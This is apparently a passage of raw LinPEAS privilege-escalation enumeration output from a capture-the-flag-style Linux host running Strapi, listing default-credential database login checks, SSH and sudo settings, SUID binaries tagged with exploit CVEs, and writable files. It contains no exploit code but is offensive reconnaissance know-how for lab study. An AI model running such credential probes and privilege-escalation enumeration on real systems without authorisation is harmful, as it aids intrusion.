strapi           pts/0    192.168.1.15     Fri Jun  4 11:29:42 +0000 2021

[+] Password policy
PASS_MAX_DAYS	99999
PASS_MIN_DAYS	0
PASS_WARN_AGE	7
ENCRYPT_METHOD SHA512

[+] User timers
 Not Found

===================================( Software Information )===================================
[+] MySQL version
mysql  Ver 14.14 Distrib 5.7.35, for Linux (x86_64) using  EditLine wrapper

[+] MySQL connection using default root/root ........... No
[+] MySQL connection using root/toor ................... No
[+] MySQL connection using root/NOPASS ................. No
[+] Looking for mysql credentials and exec
From '/etc/mysql/mysql.conf.d/mysqld.cnf' Mysql user: user		= mysql
Found readable /etc/mysql/my.cnf
!includedir /etc/mysql/conf.d/
!includedir /etc/mysql/mysql.conf.d/

[+] PostgreSQL version and pgadmin credentials
 Not Found

[+] PostgreSQL connection to template0 using postgres/NOPASS ........ No
[+] PostgreSQL connection to template1 using postgres/NOPASS ........ No
[+] PostgreSQL connection to template0 using pgsql/NOPASS ........... No
[+] PostgreSQL connection to template1 using pgsql/NOPASS ........... No

[+] Apache server info
Version: Server version: Apache/2.4.29 (Ubuntu)
Server built:   2021-06-18T11:06:22

[+] Looking for PHPCookies
 Not Found

[+] Looking for Wordpress wp-config.php files
wp-config.php Not Found

[+] Looking for Tomcat users file
tomcat-users.xml Not Found

[+] Mongo information
 Not Found

[+] Looking for supervisord configuration file
supervisord.conf Not Found

[+] Looking for cesi configuration file
cesi.conf Not Found

[+] Looking for Rsyncd config file
/usr/share/doc/rsync/examples/rsyncd.conf
[ftp]
	comment = public archive
	path = /var/www/pub
	use chroot = yes
	lock file = /var/lock/rsyncd
	read only = yes
	list = yes
	uid = nobody
	gid = nogroup
	strict modes = yes
	ignore errors = no
	ignore nonreadable = yes
	transfer logging = no
	timeout = 600
	refuse options = checksum dry-run
	dont compress = *.gz *.tgz *.zip *.z *.rpm *.deb *.iso *.bz2 *.tbz

[+] Looking for Hostapd config file
hostapd.conf Not Found

[+] Looking for wifi conns file
 Not Found

[+] Looking for Anaconda-ks config files
anaconda-ks.cfg Not Found

[+] Looking for .vnc directories and their passwd files
.vnc Not Found

[+] Looking for ldap directories and their hashes
/etc/ldap
The password hash is from the {SSHA} to 'structural'

[+] Looking for .ovpn files and credentials
.ovpn Not Found

[+] Looking for ssl/ssh files
PermitRootLogin yes
ChallengeResponseAuthentication no
UsePAM yes
PasswordAuthentication yes
  --> Some certificates were found:
/etc/pollinate/entropy.ubuntu.com.pem
/opt/strapi/myapi/node_modules/public-encrypt/test/test_key.pem
/opt/strapi/myapi/node_modules/public-encrypt/test/test_rsa_privkey_encrypted.pem
/opt/strapi/myapi/node_modules/public-encrypt/test/test_rsa_pubkey.pem
/opt/strapi/myapi/node_modules/public-encrypt/test/test_rsa_privkey.pem
/opt/strapi/myapi/node_modules/public-encrypt/test/test_cert.pem

Looking inside /etc/ssh/ssh_config for interesting info
Host *
    SendEnv LANG LC_*
    HashKnownHosts yes
    GSSAPIAuthentication yes

[+] Looking for unexpected auth lines in /etc/pam.d/sshd
No

[+] Looking for Cloud credentials (AWS, Azure, GC)

[+] NFS exports?
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation/nfs-no_root_squash-misconfiguration-pe
/etc/exports Not Found

[+] Looking for kerberos conf files and tickets
[i] https://book.hacktricks.xyz/pentesting/pentesting-kerberos-88#pass-the-ticket-ptt
krb5.conf Not Found
tickets kerberos Not Found
klist Not Found

[+] Looking for Kibana yaml
kibana.yml Not Found

[+] Looking for Knock configuration
Knock.config Not Found

[+] Looking for logstash files
 Not Found

[+] Looking for elasticsearch files
 Not Found

[+] Looking for Vault-ssh files
vault-ssh-helper.hcl Not Found

[+] Looking for AD cached hahses
cached hashes Not Found

[+] Looking for screen sessions
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#open-shell-sessions
No Sockets found in /run/screen/S-strapi.

[+] Looking for tmux sessions
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#open-shell-sessions
tmux Not Found

[+] Looking for Couchdb directory

[+] Looking for redis.conf

[+] Looking for dovecot files
dovecot credentials Not Found

[+] Looking for mosquitto.conf

[+] Looking for neo4j auth file

[+] Looking Cloud-Init conf file
Found readable /etc/cloud/cloud.cfg
     lock_passwd: True
     groups: [adm, audio, cdrom, dialout, dip, floppy, lxd, netdev, plugdev, sudo, video]
     sudo: ["ALL=(ALL) NOPASSWD:ALL"]

====================================( Interesting Files )=====================================
[+] SUID - Check easy privesc, exploits and write perms
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#commands-with-sudo-and-suid-commands
/usr/bin/sudo		--->	/sudo$
/usr/bin/newgidmap
/usr/bin/traceroute6.iputils
/usr/bin/newuidmap
/usr/bin/gpasswd
/usr/bin/at		--->	RTru64_UNIX_4.0g(CVE-2002-1614)
/usr/bin/chfn		--->	SuSE_9.3/10
/usr/bin/passwd		--->	Apple_Mac_OSX(03-2006)/Solaris_8/9(12-2004)/SPARC_8/9/Sun_Solaris_2.3_to_2.5.1(02-1997)
/usr/bin/newgrp		--->	HP-UX_10.20
/usr/bin/pkexec		--->	Linux4.10_to_5.1.17(CVE-2019-13272)/rhel_6(CVE-2011-1485)
/usr/bin/chsh
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/eject/dmcrypt-get-device
/usr/lib/snapd/snap-confine
/usr/lib/policykit-1/polkit-agent-helper-1
/bin/fusermount
/bin/ping
/bin/su
/bin/umount		--->	BSD/Linux(08-1996)
/bin/mount		--->	Apple_Mac_OSX(Lion)_Kernel_xnu-1699.32.7_except_xnu-1699.24.8

[+] SGID
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#commands-with-sudo-and-suid-commands
/sbin/pam_extrausers_chkpwd
/sbin/unix_chkpwd
/usr/bin/mlocate
/usr/bin/bsd-write
/usr/bin/chage
/usr/bin/at		--->	RTru64_UNIX_4.0g(CVE-2002-1614)
/usr/bin/wall
/usr/bin/crontab
/usr/bin/ssh-agent
/usr/bin/expiry
/usr/lib/x86_64-linux-gnu/utempter/utempter

[+] Capabilities
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#capabilities
/usr/bin/mtr-packet = cap_net_raw+ep

[+] Users with capabilities

[+] .sh files in path
/usr/bin/gettext.sh
/usr/bin/gettext.sh

[+] Files (scripts) in /etc/profile.d/
total 36
drwxr-xr-x  2 root root 4096 Aug  3 21:16 .
drwxr-xr-x 99 root root 4096 Aug 23 11:29 ..
-rw-r--r--  1 root root   96 Sep 27  2019 01-locale-fix.sh
-rw-r--r--  1 root root  833 Feb  2  2021 apps-bin-path.sh
-rw-r--r--  1 root root  664 Apr  2  2018 bash_completion.sh
-rw-r--r--  1 root root 1003 Dec 29  2015 cedilla-portuguese.sh
-rw-r--r--  1 root root 1557 Dec  4  2017 Z97-byobu.sh
-rwxr-xr-x  1 root root  873 Jun  3  2020 Z99-cloudinit-warnings.sh
-rwxr-xr-x  1 root root 3417 Jun  3  2020 Z99-cloud-locale-test.sh

[+] Hashes inside passwd file? ........... No
[+] Credentials in fstab/mtab? ........... No
[+] Can I read shadow files? ............. No
[+] Can I read root folder? .............. No

[+] Looking for root files in home dirs (limit 20)
/home
/home/developer/.bash_history
/home/developer/.viminfo

[+] Looking for others files in folders owned by me

[+] Readable files belonging to root and readable by me but not world readable

[+] Modified interesting files in the last 5mins
linpeas.sh: line 1591: /bin/sed: Argument list too long

[+] Writable log files (logrotten)
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#logrotate-exploitation
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
linpeas.sh: line 1599: /bin/grep: Argument list too long
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_10_03_129Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_10_53_868Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_28_34_561Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_10_29_503Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-03T19_31_24_805Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_10_29_533Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_28_34_522Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_10_03_095Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_10_53_831Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_19_48_077Z-debug.log
Writable: /opt/strapi/.npm/_logs/2021-11-04T16_19_48_107Z-debug.log
Writable: /opt/strapi/.pm2/logs/myapi-error.log
Writable: /opt/strapi/.pm2/logs/myapi-out.log
Writable: /opt/strapi/.pm2/pm2.log
Writable: /opt/strapi/myapi/node_modules/mpath/bench.log
Writable: /opt/strapi/myapi/node_modules/fbjs/node_modules/core-js/modules/core.log.js
Writable: /opt/strapi/myapi/node_modules/fbjs/node_modules/core-js/library/modules/core.log.js
Writable: /opt/strapi/myapi/node_modules/showdown/performance.log.md

[+] Files inside /opt/strapi (limit 20)
total 48
drwxr-xr-x 9 strapi strapi 4096 Aug  2 19:32 .
drwxr-xr-x 3 root   root   4096 May 26 14:24 ..
-rw-r--r-- 1 strapi strapi  231 Jun  1 12:50 .bash_logout
-rw-r--r-- 1 strapi strapi 3810 Jun  1 12:49 .bashrc
drwx------ 2 strapi strapi 4096 May 26 14:29 .cache
drwx------ 3 strapi strapi 4096 May 26 14:30 .config
drwx------ 3 strapi strapi 4096 Nov  4 16:25 .gnupg
drwxrwxr-x 3 strapi strapi 4096 Jun  1 12:07 .local
drwxr-xr-x 9 strapi strapi 4096 Nov  4 16:24 myapi
drwxrwxr-x 5 strapi strapi 4096 Nov  4 16:28 .npm
drwxrwxr-x 5 strapi strapi 4096 Nov  3 16:49 .pm2
-rw-r--r-- 1 strapi strapi  807 Apr  4  2018 .profile

[+] Files inside others home (limit 20)
/home/developer/.profile
/home/developer/.bashrc
/home/developer/.bash_logout
/home/developer/composer-setup.php
/home/developer/user.txt

[+] Looking for installed mail applications

[+] Mails (limit 50)

[+] Backup files?
-rw-r--r-- 1 root root 2765 Aug  6  2020 /etc/apt/sources.list.curtin.old

[+] Looking for tables inside readable .db/.sqlite files (limit 100)

[+] Web files?(output limit)
/var/www/:
total 12K
drwxr-xr-x  3 root root 4.0K May 25 19:23 .
drwxr-xr-x 14 root root 4.0K May 25 19:23 ..
drwxr-xr-x  3 root root 4.0K Jul 30 07:18 html

/var/www/html:
total 28K
drwxr-xr-x 3 root root 4.0K Jul 30 07:18 .
drwxr-xr-x 3 root root 4.0K May 25 19:23 ..

[+] Readable *_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .gitconfig, .git-credentials, .git, .svn, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#read-sensitive-data
-rw-r--r-- 1 root root 807 Apr  4  2018 /etc/skel/.profile
-rw-r--r-- 1 root root 3771 Apr  4  2018 /etc/skel/.bashrc
-rw-r--r-- 1 root root 2319 Apr  4  2018 /etc/bash.bashrc
lrwxrwxrwx 1 root root 9 Aug  2 12:05 /home/developer/.bash_history -> /dev/null
Looking for possible passwords inside /home/developer/.bash_history

-rw-r--r-- 1 root root 3106 Aug 14  2019 /usr/share/base-files/dot.bashrc
-rw-r--r-- 1 root root 2889 Dec  4  2017 /usr/share/byobu/profiles/bashrc
-rw-r--r-- 1 root root 802 Aug 13  2017 /usr/share/doc/adduser/examples/adduser.local.conf.examples/skel/dot.bashrc
-rw-r--r-- 1 root root 2778 Aug 13  2017 /usr/share/doc/adduser/examples/adduser.local.conf.examples/bash.bashrc
-rw-r--r-- 1 root root 477 Nov 19  2020 /usr/lib/node_modules/pm2/node_modules/@pm2/io/docker-compose.yml
-rw-r--r-- 1 root root 886 Oct 26  1985 /usr/lib/node_modules/strapi/node_modules/knex/scripts/stress-test/docker-compose.yml
-rw-r--r-- 1 strapi strapi 807 Apr  4  2018 /opt/strapi/.profile
-rw-r--r-- 1 strapi strapi 3810 Jun  1 12:49 /opt/strapi/.bashrc
-rw-rw-r-- 1 strapi strapi 2495 Oct 26  1985 /opt/strapi/myapi/node_modules/strapi-hook-knex/node_modules/knex/scripts/docker-compose.yml
-rw-rw-r-- 1 strapi strapi 886 Oct 26  1985 /opt/strapi/myapi/node_modules/strapi-hook-knex/node_modules/knex/scripts/stress-test/docker-compose.yml
-rw-rw-r-- 1 strapi strapi 886 Oct 26  1985 /opt/strapi/myapi/node_modules/strapi-utils/node_modules/knex/scripts/stress-test/docker-compose.yml
-rw-rw-r-- 1 strapi strapi 3352 Oct 26  1985 /opt/strapi/myapi/node_modules/knex/scripts/docker-compose.yml
-rw-rw-r-- 1 strapi strapi 886 Oct 26  1985 /opt/strapi/myapi/node_modules/knex/scripts/stress-test/docker-compose.yml

[+] All hidden files (not in /sys/ or the ones listed in the previous check) (limit 70)
-rw-r--r-- 1 root root 20 Nov  3 16:48 /run/cloud-init/.instance-id
-rw-r--r-- 1 root root 2 Nov  3 16:48 /run/cloud-init/.ds-identify.result
-rw-r--r-- 1 root root 0 Nov  3 16:48 /run/network/.ifstate.lock
-rw------- 1 root root 0 Aug  6  2020 /etc/.pwd.lock
-rw-r--r-- 1 root root 220 Apr  4  2018 /etc/skel/.bash_logout
-rw-r--r-- 1 root root 1531 May 25 11:43 /etc/apparmor.d/cache/.features
-rw-r----- 1 developer developer 242 Jun  1 12:53 /home/developer/.bash_logout
-rw-r--r-- 1 root root 86907 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/.cache.mk
-rw-r--r-- 1 root root 217301 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/.config
-rw-r--r-- 1 root root 217425 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/.config.old
-rw-r--r-- 1 root root 14044 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/kernel/.bounds.s.cmd
-rw-r--r-- 1 root root 155 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.kexec-purgatory.c.cmd
-rw-r--r-- 1 root root 1549 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.entry64.o.cmd
-rw-r--r-- 1 root root 5914 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.string.o.cmd
-rw-r--r-- 1 root root 1669 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.setup-x86_64.o.cmd
-rw-r--r-- 1 root root 7987 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.sha256.o.cmd
-rw-r--r-- 1 root root 11493 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.purgatory.o.cmd
-rw-r--r-- 1 root root 1529 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.stack.o.cmd
-rw-r--r-- 1 root root 359 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/purgatory/.purgatory.ro.cmd
-rw-r--r-- 1 root root 252 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/asm/.syscalls_64.h.cmd
-rw-r--r-- 1 root root 364 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/asm/.xen-hypercalls.h.cmd
-rw-r--r-- 1 root root 280 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/asm/.unistd_32_ia32.h.cmd
-rw-r--r-- 1 root root 252 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/asm/.syscalls_32.h.cmd
-rw-r--r-- 1 root root 276 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/asm/.unistd_64_x32.h.cmd
-rw-r--r-- 1 root root 280 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/uapi/asm/.unistd_64.h.cmd
-rw-r--r-- 1 root root 300 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/uapi/asm/.unistd_x32.h.cmd
-rw-r--r-- 1 root root 275 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/include/generated/uapi/asm/.unistd_32.h.cmd
-rw-r--r-- 1 root root 60214 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/kernel/.asm-offsets.s.cmd
-rw-r--r-- 1 root root 146 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/tools/.relocs.cmd
-rw-r--r-- 1 root root 4645 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/tools/.relocs_32.o.cmd
-rw-r--r-- 1 root root 4645 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/tools/.relocs_64.o.cmd
-rw-r--r-- 1 root root 4624 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/arch/x86/tools/.relocs_common.o.cmd
-rw-r--r-- 1 root root 962 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/.missing-syscalls.d
-rw-r--r-- 1 root root 5020 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.fixdep.o.cmd
-rw-r--r-- 1 root root 1841 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.objtool-in.o.cmd
-rw-r--r-- 1 root root 6672 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.pager.o.cmd
-rw-r--r-- 1 root root 7348 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.builtin-orc.o.cmd
-rw-r--r-- 1 root root 435 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.fixdep-in.o.cmd
-rw-r--r-- 1 root root 6267 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.objtool.o.cmd
-rw-r--r-- 1 root root 1980 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.subcmd-config.o.cmd
-rw-r--r-- 1 root root 7804 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.run-command.o.cmd
-rw-r--r-- 1 root root 5769 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.sigchain.o.cmd
-rw-r--r-- 1 root root 6097 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.parse-options.o.cmd
-rw-r--r-- 1 root root 1283 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.libsubcmd-in.o.cmd
-rw-r--r-- 1 root root 7987 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.check.o.cmd
-rw-r--r-- 1 root root 4346 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.str_error_r.o.cmd
-rw-r--r-- 1 root root 7911 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.orc_gen.o.cmd
-rw-r--r-- 1 root root 7086 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.builtin-check.o.cmd
-rw-r--r-- 1 root root 8304 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.elf.o.cmd
-rw-r--r-- 1 root root 8225 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.orc_dump.o.cmd
-rw-r--r-- 1 root root 4130 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.fixdep.o.d
-rw-r--r-- 1 root root 6307 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.exec-cmd.o.cmd
-rw-r--r-- 1 root root 5720 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.libstring.o.cmd
-rw-r--r-- 1 root root 464 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/arch/x86/.objtool-in.o.cmd
-rw-r--r-- 1 root root 8571 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/arch/x86/.decode.o.cmd
-rw-r--r-- 1 root root 6797 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.help.o.cmd
-rw-r--r-- 1 root root 7798 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/tools/objtool/.special.o.cmd
-rw-r--r-- 1 root root 3536 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/.conmakehash.cmd
-rw-r--r-- 1 root root 5401 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/.insert-sys-cert.cmd
-rw-r--r-- 1 root root 5474 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/basic/.fixdep.cmd
-rw-r--r-- 1 root root 1528 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/basic/.bin2c.cmd
-rw-r--r-- 1 root root 6321 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/kconfig/.zconf.tab.o.cmd
-rw-r--r-- 1 root root 5553 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/kconfig/.conf.o.cmd
-rw-r--r-- 1 root root 110 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/kconfig/.conf.cmd
-rw-r--r-- 1 root root 5820 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/mod/.sumversion.o.cmd
-rw-r--r-- 1 root root 6203 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/mod/.modpost.o.cmd
-rw-r--r-- 1 root root 129 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/mod/.modpost.cmd
-rw-r--r-- 1 root root 3243 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/mod/.empty.o.cmd
-rw-r--r-- 1 root root 3736 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/mod/.mk_elfconfig.cmd
-rw-r--r-- 1 root root 4820 Jul 30 12:39 /usr/src/linux-headers-4.15.0-154-generic/scripts/mod/.file2alias.o.cmd

[+] Readable files inside /tmp, /var/tmp, /var/backups(limit 70)
-rw-r--r-- 1 root root 51200 Nov  4 06:25 /var/backups/alternatives.tar.0
-rw-r--r-- 1 root root 34123 Aug 23 11:28 /var/backups/apt.extended_states.0
-rw-r--r-- 1 root root 3672 Jul 28 16:28 /var/backups/apt.extended_states.3.gz
-rw-r--r-- 1 root root 207 May 26 12:11 /var/backups/dpkg.statoverride.0
-rw-r--r-- 1 root root 3667 Aug  2 12:07 /var/backups/apt.extended_states.2.gz
-rw-r--r-- 1 root root 3646 Aug  4 01:34 /var/backups/apt.extended_states.1.gz
-rw-r--r-- 1 root root 3828 Jun  4 11:18 /var/backups/apt.extended_states.4.gz
-rw-r--r-- 1 root root 3684 May 25 23:47 /var/backups/apt.extended_states.6.gz
-rw-r--r-- 1 root root 437 May 25 11:03 /var/backups/dpkg.diversions.0
-rw-r--r-- 1 root root 627453 Aug 23 11:30 /var/backups/dpkg.status.0
-rw-r--r-- 1 root root 3800 May 26 14:20 /var/backups/apt.extended_states.5.gz

[+] Interesting writable files owned by me or writable by everyone (not in Home)
[i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#writable-files
/dev/mqueue
/dev/mqueue/linpeas.txt17196
/dev/shm
/opt/strapi
/run/lock
/run/screen
/run/screen/S-strapi
/run/user/1001
/run/user/1001/gnupg
/run/user/1001/systemd
/tmp
/tmp/.font-unix
/tmp/.ICE-unix
/tmp/.Test-unix
/tmp/tmux-1001
/tmp/.X11-unix
/tmp/.XIM-unix
/var/crash
/var/lib/lxcfs/cgroup/memory/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/accounts-daemon.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/atd.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/boot.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/cloud-config.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/cloud-final.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/cloud-init.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/cron.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/customboot.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/dbus.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/dev-hugepages.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/dev-mqueue.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/dev-ubuntu\x2dvg-swap.swap/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/irqbalance.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/lvm2-lvmetad.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/lxcfs.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/mysql.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/networkd-dispatcher.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/nginx.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/open-vm-tools.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/polkit.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/proc-sys-fs-binfmt_misc.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/rsyslog.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/snapd.socket/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/ssh.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/sys-fs-fuse-connections.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/sys-kernel-config.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/sys-kernel-debug.mount/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/systemd-journald.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/systemd-logind.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/systemd-networkd.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/systemd-timesyncd.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/systemd-udevd.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/system-getty.slice/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/system-lvm2\x2dpvscan.slice/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/system.slice/vgauth.service/cgroup.event_control
/var/lib/lxcfs/cgroup/memory/user.slice/cgroup.event_control
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/cgroup.clone_children
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/cgroup.procs
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/init.scope
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/init.scope/cgroup.clone_children
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/init.scope/cgroup.procs
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/init.scope/notify_on_release
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/init.scope/tasks
/var/lib/lxcfs/cgroup/name=systemd/user.slice/user-1001.slice/user@1001.service/tasks
/var/lib/php/sessions
/var/tmp

